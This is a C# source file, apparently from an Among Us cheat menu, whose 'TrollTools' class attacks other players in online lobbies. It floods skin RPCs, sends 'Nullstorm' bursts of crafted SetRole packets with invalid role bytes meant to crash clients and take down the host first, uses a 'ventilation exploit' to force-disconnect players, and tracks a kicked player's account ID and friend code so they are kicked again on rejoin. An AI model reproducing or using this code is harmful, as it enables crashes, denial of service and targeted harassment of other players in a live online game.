using System;
using System.Collections.Generic;
using AmongUs.Data;
using AmongUs.Matchmaking;
using Hazel;
using HydraMenu.network;
using InnerNet;
using UnityEngine;
using HydraTools = HydraMenu.Utilities;

namespace HydralumMobile;

internal static class TrollTools
{
    private const string MissingCosmetic = "missing";

    // Skin Overflow
    private const float OverflowDuration = 30f;
    private const float OverflowWaveInterval = 0.12f;
    private const int SkinRpcsPerWave = 1;

    private static readonly List<string> overflowSkins = new();

    private static bool skinOverflow;
    private static int overflowGameId;
    private static int overflowSkinIndex;
    private static float overflowEnds;
    private static float nextOverflowWave;

    // Nullstorm: unicast GameDataTo carrying a hostile SetRole flood.
    private const byte UnicastId = 6;
    private const byte BodyId = 2;
    private const byte SetRoleOp = 0x0E;
    private const int BurstsPerTarget = 7;
    private const int PacketsPerBurst = 50;
    private const int HostExtraBursts = 7;
    private const uint RussianFilter = 8u;

    // Deliberately hostile role bytes. 255 is outside RoleTypes so the
    // client's role lookup runs off the end of its table and throws.
    // 6 and 7 are the ghost roles, which force ghost assignment onto a
    // living player. The rest keep flipping crewmate/impostor so the role
    // behaviour, kill button and HUD banner are rebuilt every packet.
    private static readonly byte[] NullstormRoles =
    {
        255, 6, 7, 1, 0, 2, 3, 4, 5
    };

    // Nullstorm is armed so it can be pressed before joining a lobby.
    private static bool nullstormArmed;
    private static bool nullstormSending;
    private static int nullstormGameId;
    private static float nullstormReadyAt;

    private static int nullstormRoleIndex;
    private static float nextNullstormProbe;
    private static string nullstormReason;

    // Anti-Rejoin
    private static bool antiRejoin;
    private static WatchedPlayer watched;
    private static float nextAntiRejoinScan;
    private static float nextAntiRejoinKick;

    private sealed class WatchedPlayer
    {
        internal int GameId;
        internal int ClientId;
        internal string Puid = "";
        internal string FriendCode = "";
        internal string LastName = "";
    }

    internal static bool AntiRejoin
    {
        get => antiRejoin;
        set
        {
            antiRejoin = value;
            nextAntiRejoinScan = 0f;
            nextAntiRejoinKick = 0f;

            if (!value)
                watched = null;
        }
    }

    internal static string SkinOverflowLabel
    {
        get
        {
            if (!skinOverflow)
                return "Skin Overflow";

            int remaining = Mathf.Max(
                0,
                Mathf.CeilToInt(overflowEnds - Time.unscaledTime)
            );

            return $"Skin Overflow — {remaining}s";
        }
    }

    internal static string NullstormLabel
    {
        get
        {
            if (nullstormSending)
                return "Nullstorm — Sending";

            return nullstormArmed
                ? "Nullstorm — Armed"
                : "Nullstorm";
        }
    }

    internal static string WatchedStatus
    {
        get
        {
            if (watched == null)
            {
                return "Anti-Rejoin target: disconnect a player first.";
            }

            string identity;

            if (watched.Puid.Length > 0)
            {
                identity = "PUID";
            }
            else if (watched.FriendCode.Length > 0)
            {
                identity = "friend code";
            }
            else
            {
                identity =
                    "client ID fallback; no stable account identity was available";
            }

            return $"Anti-Rejoin target: {watched.LastName} ({identity}).";
        }
    }

    internal static void StartSkinOverflow()
    {
        AmongUsClient client = AmongUsClient.Instance;
        PlayerControl me = PlayerControl.LocalPlayer;

        if (client == null ||
            !client.AmConnected ||
            me == null ||
            me.Data == null ||
            LobbyBehaviour.Instance == null)
        {
            Say("Join a lobby first.");
            return;
        }

        if (client.AmHost)
        {
            Say(
                "Skin Overflow is intended for someone else's lobby; " +
                "join as a non-host."
            );
            return;
        }

        if (nullstormSending)
        {
            Say("Wait for Nullstorm to finish first.");
            return;
        }

        CacheOverflowSkins();

        overflowGameId = client.GameId;
        overflowSkinIndex = 0;
        overflowEnds = Time.unscaledTime + OverflowDuration;
        nextOverflowWave = Time.unscaledTime;
        skinOverflow = true;

        Say(
            $"Skin Overflow started with {overflowSkins.Count} skin IDs " +
            "for up to 30 seconds."
        );
    }

    internal static void StopSkinOverflow()
    {
        skinOverflow = false;
        overflowEnds = 0f;
        nextOverflowWave = 0f;
    }

    private static void CacheOverflowSkins()
    {
        overflowSkins.Clear();

        HatManager manager = HatManager.Instance;

        if (manager != null && manager.allSkins != null)
        {
            for (int i = 0; i < manager.allSkins.Length; i++)
            {
                SkinData skin = manager.allSkins[i];

                if (skin == null || string.IsNullOrEmpty(skin.ProductId))
                    continue;

                overflowSkins.Add(skin.ProductId);
            }
        }

        if (overflowSkins.Count == 0)
            overflowSkins.Add(MissingCosmetic);
    }

    private static void TickSkinOverflow()
    {
        if (!skinOverflow)
            return;

        float now = Time.unscaledTime;
        AmongUsClient client = AmongUsClient.Instance;
        PlayerControl me = PlayerControl.LocalPlayer;

        if (client == null ||
            !client.AmConnected ||
            client.GameId != overflowGameId ||
            me == null ||
            me.Data == null ||
            LobbyBehaviour.Instance == null ||
            now >= overflowEnds)
        {
            StopSkinOverflow();
            return;
        }

        if (now < nextOverflowWave)
            return;

        nextOverflowWave = now + OverflowWaveInterval;

        NetworkedPlayerInfo.PlayerOutfit outfit = me.CurrentOutfit;

        if (outfit == null)
        {
            StopSkinOverflow();
            return;
        }

        var batch = new BatchedMessage
        {
            skipLocalHandling = true
        };

        for (int i = 0; i < SkinRpcsPerWave; i++)
        {
            string skin = overflowSkins[overflowSkinIndex];

            overflowSkinIndex =
                (overflowSkinIndex + 1) % overflowSkins.Count;

            batch.QueueSetSkinStr(
                me,
                skin,
                ++outfit.SkinSequenceId
            );
        }

        batch.FinishBatch();
    }

    internal static void StartNullstorm()
    {
        nullstormArmed = true;
        nullstormSending = false;
        nullstormGameId = 0;
        nullstormReadyAt = 0f;
        nextNullstormProbe = 0f;

        if (LobbyBehaviour.Instance == null ||
            PlayerControl.LocalPlayer == null)
        {
            Say(
                "Nullstorm armed. Join a public lobby; it will wait for " +
                "the lobby and then use Nocturne's original packet burst."
            );
        }
        else
        {
            Say(
                "Nullstorm armed. It will fire after the 2-second lobby " +
                "safety delay using Nocturne's original packet burst."
            );
        }
    }

    internal static void StopNullstorm()
    {
        ResetNullstorm();
        Say("Nullstorm disarmed.");
    }

    private static void ResetNullstorm()
    {
        nullstormArmed = false;
        nullstormSending = false;
        nullstormGameId = 0;
        nullstormReadyAt = 0f;
    }

    private static void TickNullstorm()
    {
        if (!nullstormArmed || nullstormSending)
            return;

        AmongUsClient client = AmongUsClient.Instance;
        PlayerControl me = PlayerControl.LocalPlayer;

        if (client == null ||
            !client.AmConnected ||
            me == null ||
            me.Data == null ||
            client.GameId == 0 ||
            LobbyBehaviour.Instance == null)
        {
            return;
        }

        float now = Time.unscaledTime;

        // Start the safety delay again if the armed player joins another room.
        if (nullstormGameId != client.GameId)
        {
            nullstormGameId = client.GameId;
            nullstormReadyAt = now + 2f;
        }

        if (now < nullstormReadyAt)
            return;

        // Preserve Nocturne's public-lobby and Russian-language restrictions.
        if (NullstormReason != null)
            return;

        var targets = new List<PlayerControl>();
        PlayerControl host = null;

        foreach (PlayerControl player in PlayerControl.AllPlayerControls)
        {
            if (player == null ||
                player.Data == null ||
                player.Data.Disconnected)
            {
                continue;
            }

            if (player.OwnerId == client.ClientId)
                continue;

            if (PlayerTools.IsHost(player))
                host = player;

            targets.Add(player);
        }

        if (targets.Count == 0)
            return;

        // Disarm before sending so a disconnect or exception cannot make it
        // automatically fire a second time.
        nullstormArmed = false;

        // Do not add skin RPC traffic to the burst.
        StopSkinOverflow();

        nullstormSending = true;

        try
        {
            nullstormRoleIndex = 0;

            int hits = 0;
            int sent = 0;

            // Host first, at double volume, while the socket has no backlog.
            // A dead host takes the lobby with it, so this lands before the
            // send buffer can choke on the rest.
            if (host != null &&
                host.Data != null &&
                !host.Data.Disconnected)
            {
                SendNullstormTo(
                    client,
                    host,
                    BurstsPerTarget + HostExtraBursts
                );

                sent +=
                    (BurstsPerTarget + HostExtraBursts) * PacketsPerBurst;

                hits++;
            }

            foreach (PlayerControl target in targets)
            {
                if (target == host ||
                    target == null ||
                    target.Data == null ||
                    target.Data.Disconnected)
                {
                    continue;
                }

                // No 0.04s packet pacing and no 0.08s burst pacing.
                // All bursts go out immediately.
                SendNullstormTo(client, target, BurstsPerTarget);

                sent += BurstsPerTarget * PacketsPerBurst;

                hits++;
            }

            if (hits > 0)
            {
                Say(
                    $"Nullstorm sent {sent} hostile setrole packets to " +
                    $"{hits} player(s), host first."
                );
            }
        }
        finally
        {
            nullstormSending = false;
        }
    }

    private static string NullstormReason
    {
        get
        {
            if (Time.unscaledTime >= nextNullstormProbe)
                ProbeNullstorm();

            return nullstormReason;
        }
    }

    private static void ProbeNullstorm()
    {
        nextNullstormProbe = Time.unscaledTime + 0.25f;

        if (GameRussian())
        {
            nullstormReason = "Russian game language";
            return;
        }

        if (FilterRussian())
        {
            nullstormReason = "Russian language filter";
            return;
        }

        InnerNetClient net = AmongUsClient.Instance;

        if (LobbyBehaviour.Instance != null &&
            net != null &&
            !net.IsGamePublic)
        {
            nullstormReason = "private lobby";
            return;
        }

        nullstormReason = null;
    }

    private static bool GameRussian()
    {
        if (DataManager.Settings == null ||
            DataManager.Settings.Language == null)
        {
            return false;
        }

        return DataManager.Settings.Language.CurrentLanguage ==
               SupportedLangs.Russian;
    }

    private static bool FilterRussian()
    {
        if (DataManager.Settings == null ||
            DataManager.Settings.Multiplayer == null)
        {
            return false;
        }

        return HasRussian(
                   DataManager.Settings.Multiplayer.ClassicFilterSet
               )
               || HasRussian(
                   DataManager.Settings.Multiplayer.HnSFilterSet
               );
    }

    private static bool HasRussian(GameFilterSet set)
    {
        if (set == null || set.Filters == null)
            return false;

        foreach (GameFilter filter in set.Filters)
        {
            if (filter == null || filter.Key != "Language")
                continue;

            ISubFilter sub = filter.SubFilter;

            if (sub == null)
                continue;

            LanguageFilter language = sub.TryCast<LanguageFilter>();

            return language != null &&
                   (language.AcceptedValues & RussianFilter) != 0;
        }

        return false;
    }

    private static void SendNullstormTo(
        InnerNetClient net,
        PlayerControl target,
        int bursts)
    {
        // Captured once per target so a mid-flood disconnect cannot move
        // the envelope onto a different object.
        int gameId = net.GameId;
        int senderId = net.ClientId;
        int recipientId = target.OwnerId;
        uint netId = target.NetId;

        for (int burst = 0; burst < bursts; burst++)
        {
            for (int i = 0; i < PacketsPerBurst; i++)
            {
                byte role =
                    NullstormRoles[
                        nullstormRoleIndex++ % NullstormRoles.Length
                    ];

                MessageWriter writer =
                    MessageWriter.Get(SendOption.Reliable);

                try
                {
                    writer.StartMessage(UnicastId);
                    writer.Write(gameId);
                    writer.WritePacked(senderId);
                    writer.Write(recipientId);

                    writer.StartMessage(BodyId);
                    writer.WritePacked(netId);

                    writer.Write(SetRoleOp);
                    writer.Write(role);
                    writer.Write(role != 0 && role != 255);

                    writer.EndMessage();
                    writer.EndMessage();

                    net.SendOrDisconnect(writer);
                }
                finally
                {
                    writer.Recycle();
                }
            }
        }
    }

    internal static void DisconnectPlayer(PlayerControl player)
    {
        if (!PlayerTools.Here(player))
        {
            Say("That player has already left.");
            return;
        }

        if (player.AmOwner)
        {
            Say("Choose another player, not yourself.");
            return;
        }

        string name = PlayerTools.Name(player);

        if (!DisconnectNow(player, out string message))
        {
            Say(message);
            return;
        }

        Remember(
            player,
            AmongUsClient.Instance.GameId
        );

        nextAntiRejoinKick = Time.unscaledTime + 1.5f;
        nextAntiRejoinScan = 0f;

        Say($"{message} {name} is now remembered for Anti-Rejoin.");
    }

    private static bool DisconnectNow(
        PlayerControl player,
        out string message)
    {
        AmongUsClient client = AmongUsClient.Instance;

        if (client == null ||
            !client.AmConnected ||
            !PlayerTools.Here(player))
        {
            message = "Join a game with that player first.";
            return false;
        }

        // The targeted Nocturne lobby attack has been removed.
        // Ventilation disconnect is intentionally in-game only.
        if (ShipStatus.Instance == null)
        {
            message =
                "Targeted disconnect is now in-game only. " +
                "Wait for the host to start the game.";

            return false;
        }

        if (client.AmHost)
        {
            PlayerTools.Kick(player);
            message = "Host kick sent.";
            return true;
        }

        if (PlayerTools.IsHost(player))
        {
            message =
                "The in-game ventilation exploit cannot disconnect " +
                "the lobby host.";

            return false;
        }

        if (!HydraTools.IsAnticheatPresent())
        {
            message =
                "The in-game ventilation exploit only works in " +
                "server-authoritative lobbies.";

            return false;
        }

        PlayerTools.Kick(player);
        message = "Ventilation disconnect sent.";
        return true;
    }

    private static void Remember(
        PlayerControl player,
        int gameId)
    {
        watched = new WatchedPlayer
        {
            GameId = gameId,
            ClientId = player.Data.ClientId,
            Puid = player.Data.Puid ?? "",
            FriendCode = player.Data.FriendCode ?? "",
            LastName = PlayerTools.Name(player)
        };
    }

    private static bool IsWatched(PlayerControl player)
    {
        if (watched == null ||
            player == null ||
            player.Data == null)
        {
            return false;
        }

        if (watched.Puid.Length > 0)
        {
            string puid = player.Data.Puid ?? "";

            return puid.Length > 0 &&
                   string.Equals(
                       watched.Puid,
                       puid,
                       StringComparison.Ordinal
                   );
        }

        if (watched.FriendCode.Length > 0)
        {
            string friendCode = player.Data.FriendCode ?? "";

            return friendCode.Length > 0 &&
                   string.Equals(
                       watched.FriendCode,
                       friendCode,
                       StringComparison.OrdinalIgnoreCase
                   );
        }

        return player.Data.ClientId == watched.ClientId;
    }

    private static void TickAntiRejoin()
    {
        if (!antiRejoin || watched == null)
            return;

        float now = Time.unscaledTime;

        if (now < nextAntiRejoinScan)
            return;

        nextAntiRejoinScan = now + 0.25f;

        AmongUsClient client = AmongUsClient.Instance;

        if (client == null ||
            !client.AmConnected ||
            PlayerControl.LocalPlayer == null)
        {
            return;
        }

        if (client.GameId != watched.GameId)
        {
            watched = null;
            return;
        }

        if (now < nextAntiRejoinKick)
            return;

        foreach (PlayerControl player in PlayerTools.All())
        {
            if (!PlayerTools.Here(player) ||
                player.AmOwner ||
                !IsWatched(player))
            {
                continue;
            }

            if (DisconnectNow(player, out _))
            {
                watched.ClientId = player.Data.ClientId;
                watched.LastName = PlayerTools.Name(player);
                nextAntiRejoinKick = now + 1.5f;
            }

            break;
        }
    }

    internal static void Tick()
    {
        TickSkinOverflow();

        try
        {
            TickNullstorm();
        }
        catch (Exception ex)
        {
            ResetNullstorm();

            Platform.LogError($"Nocturne Nullstorm: {ex}");

            Say(
                "Nullstorm stopped after a network error. Check the log."
            );
        }

        TickAntiRejoin();
    }

    private static void Say(string message)
        => MenuPlugin.Window.Say(message);
}